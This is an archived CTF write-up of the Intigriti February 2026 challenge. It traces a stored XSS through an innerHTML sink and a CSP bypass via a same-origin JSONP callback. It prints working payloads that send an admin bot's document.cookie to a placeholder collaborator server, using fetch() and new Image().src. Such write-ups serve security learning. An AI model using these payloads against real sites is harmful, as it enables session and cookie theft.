# Intigriti February 2026 Challenge - CTF Write-up

- **Source URL:** https://medium.com/@roguenull/intigriti-february-2026-challenge-ctf-write-up-33b7dbc17264?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260227134041/https://medium.com/@roguenull/intigriti-february-2026-challenge-ctf-write-up-33b7dbc17264
- **Fetched:** 2026-12-16
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/12800 (id 12800)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Intigriti February 2026 Challenge - CTF Write-up

Challenge Link : [https://x.com/intigriti/status/2023381870008733733](https://x.com/intigriti/status/2023381870008733733?s=20)

Following the challenge instructions, I downloaded the source code (.zip file) in order to perform a detailed analysis.

## 1. Initial Recon & Code Review.

After setting up the application locally, I began reviewing the project structure to understand how the application was organized.

The source tree revealed three main components :

app/

bot/

nginx/


At this stage, I focused on identifying : where user input is accepted, How user input is processed, where user input is rendered, whether any privileged component interacts with user content.

Since the challenge explicitly mentioned an XSS vulnerability, I prioritized reviewing : routes handling user-generated content, template rendering logic, any dynamic JavaScript functionality

## 2. Identifying User-Controlled Input

while reviewing *app/app.py*, i located the route responsible for creating posts :

/post/new


this endpoint accepts *title* and *content*. both values are directly taken from *request.form*.

At this point, i marked *content* as a potential attack vector, since blog-style content fields are common XSS targets.

## 3. Tracing How Content Is Rendered

Next, i searched for how the post content is displayed. I discovered a function responsible for processing post content before returning it :

def render\_markdown(content)


Upon reviewing this function, I observed :

It performs regex-based formatting, It converts markdown syntax to HTML, and Most Importantly It does **not escape raw HTML input**.

For Example, If a user submits :

\<script>alert(1)\</script>


The function does not sanitize it. This raised suspicion of a potential stored XSS vulnerability.

However, identifying unsanitized input is not enough. The next step was to determine **where and how this HTML is inserted into the DOM**.

## 4. **How Is the Rendered HTML Inserted into the DOM?**

After confirming that the *render\_markdown()* function returns unsanitized HTML, the next logical question was:

Even if unsafe HTML is generated, how is it actually inserted into the page?

If the content is properly escaped in the template, the vulnerability might not be exploitable. So I needed to trace the full data flow from backend to browser rendering.

**Step 1 : Inspecting the template/**Inside

*template/post\_view.html*, i found :

notice something important:

The post content is not directly embedded into the template. Instead, a JavaScript file (*preview.js*) is responsible for loading it.

This means rendering happens dynamically on the client side. So i moved to analyze *preview.js*

**Step 2 : Analyzing *preview.js***

Inside *static/js/preview.js*, i found following code block interesting :

This line is critical : *preview.innerHTML = data.html;*


This tells us:

the browser fetches rendered HTML from */api/render.*

the server returns it inside JSON

javaScript extracts data.html

it inserts that HTML directly into the DOM using innerHTML

**This is the exact insertion point.**

*Why innerHTML Is Dangerous?*

innerHTML parses a string as HTML and injects it into the DOM.

If the string contains : *\<b>Hello\</b>*

It becomes formatted text.

If it contains: *\<script>alert(1)\</script>*

The script tag is inserted into the DOM.

However, modern browsers do not automatically execute inline scripts inserted via innerHTML.

So at this stage I had :

Confirmed raw HTML injection, Identified the XSS sink (innerHTML), But execution was not yet guaranteed.

This led to the next investigation question:

*If scripts are inserted but not executed, what is preventing them?*

## 5. Why Did the Injected Script Not Execute?

Although the script tag was visible in the DOM when inspecting the page, it did not execute. to understand why, I inspected the page source (*post\_view.html*) and found the following meta tag in the beginning of the *post\_view.html* :

This revealed that the application enforces a Content Security Policy (CSP) directly via a meta tag inside the HTML document.

**Understanding the CSP Configuration**

The CSP is :

default-src ‘self’;

script-src ‘self’;

style-src ‘self’ ‘unsafe-inline’;

img-src \* data:;

connect-src \*;


The most important directive for our case was : *script-src ‘self’*

This means:

Inline scripts are blocked

Event handler attributes (e.g., *onerror*) are blocked

External scripts from other domains are blocked

Only scripts loaded from the same origin are allowed

This explains why *\<script>alert(1)\</script>* did not execute, it is considered an inline script, which violates CSP.

At this point, the investigation shifted from :

“What is blocking Script?” to “Can i execute JavaScript in a way that complies with this CSP?”

## 6. Searching for Same-Origin Script Execution

After confirming that inline scripts do not execute because of the CSP, i looked for : endpoints that return JavaScript, endpoints that take user input and reflect it in the response, functionality that is served from the same origin (to satisfy *script-src ‘self’*).

**Step 1: Reviewing *app.py* Routes again**
While reading, I found a route called ***/api/jsonp*** :

Key observations:

It returns JavaScript *(mimetype=’application/javascript’)*

The *callback* parameter is mostly user-controlled

Only *\<* and *>* are blocked in callback, and It is served from the same origin.

**Step 2 : Understanding Why This works**

I can now inject payload inside the *callback* like :

*\<script src=”/api/jsonp?callback=alert(1)//”>\</script>*

**Explanation** :

*\<script>* tag loads the JSONP endpoint

CSP allows it because it is *script-src ‘self’*

**The server returns** :

*alert(1)//({json})*

The browser executes alert(1), ignoring the commented JSON afterward.

**This bypasses the CSP blocking inline scripts.** now i had **stored XSS that bypasses CSP.**

## Analyzing the “*Report to Moderator”* feature

From Very Beginning there is *bot/* directory that looks interesting.

So I moved to inspect the bot/ directory.

Step 1 : Reviewing *bot.py*

Inside *bot.py* , I observed :

Important Observations:

The flag is stored inside a cookie.

*httpOnly* is set to False.

The bot logs in as the admin user before visiting the post.

The bot waits 5 seconds on the page.

Why This Is Important :

If *httpOnly* were set to *true*, JavaScript would not be able to read the cookie.

It means : *document.cookie* will return the flag.

So now the objective became “execute JavaScript in the bot’s browser and extract *document.cookie* (Flag).”

**First Attempt** at Data Exfiltration (CTF) via *fetch()* :

*fetch(‘https://your-collaborator-server/?c='+document.cookie)//*

So My Payload look like this :

*\<script src=”/api/jsonp?callback=fetch(‘https://your-collaborator-server/?c='+document.cookie)//”>\</script>*


However, this worked as expected. But, I observed only an OPTIONS method request coming from Bot.

**Why It Failed**

The bot sets a custom header : *X-Preview-Token*

Because of this custom header, the browser performs a CORS preflight request. since my external server did not return proper CORS headers, the browser blocked the actual request. 

this demonstrated an important lesson : 

Even with XSS, CORS restrictions still apply to *fetch()*.

My Server Response to above request :

My server should response like this in order to GET request :

*Access-Control-Request-Headers: x-preview-token*

**After looking back to CSP I Adjust the Exfiltration Method**To avoid CORS entirely, I switched to a simpler method :

new%20Image%28%29.src%3D%27https%3A%2F%2F*your-collaborator-server*%2F%3Fc%3D%27%2BencodeURIComponent%28document.cookie%29%2F%2F


**URL Decode Version** : *new Image().src=’https://your-collaborator-server/?c='+encodeURIComponent(document.cookie)//*

Why this works:

Image requests do not trigger CORS preflight, No custom headers are attached, CSP allows it (*img-src \**), and It results in a simple GET request.

Final Payload :

\<script src=”/api/jsonp?callback=new%20Image%28%29.src%3D%27https%3A%2F%2Fyour-collaborator-server%2F%3Fc%3D%27%2BencodeURIComponent%28document.cookie%29%2F%2F”>\</script>


and Flag Captured :

Flag : **INTIGRITI{019c668f-bf9f-70e8-b793–80ee7f86e00b}**

**Summary :**

Identified user-controlled input in */post/new* allowing arbitrary content submission.

Confirmed unsanitized HTML rendering via *render\_markdown()* without escaping raw HTML.

Discovered DOM injection sink through *preview.innerHTML = data.html* in *preview.js*.

Observed CSP *(script-src ‘self’)* blocking inline and external attacker scripts.

Found vulnerable */api/jsonp* endpoint allowing user-controlled JavaScript execution via *callback parameter*.

Bypassed CSP by loading same-origin JSONP with a malicious *callback* inside a *\<script>* tag.

Analyzed moderator feature (BOT )and discovered the flag cookie was accessible *(httpOnly=False)*.

Exfiltrated the flag using *new Image().src* to avoid CORS restrictions triggered by *fetch()*.

*till next time, stay null. 0\_0*
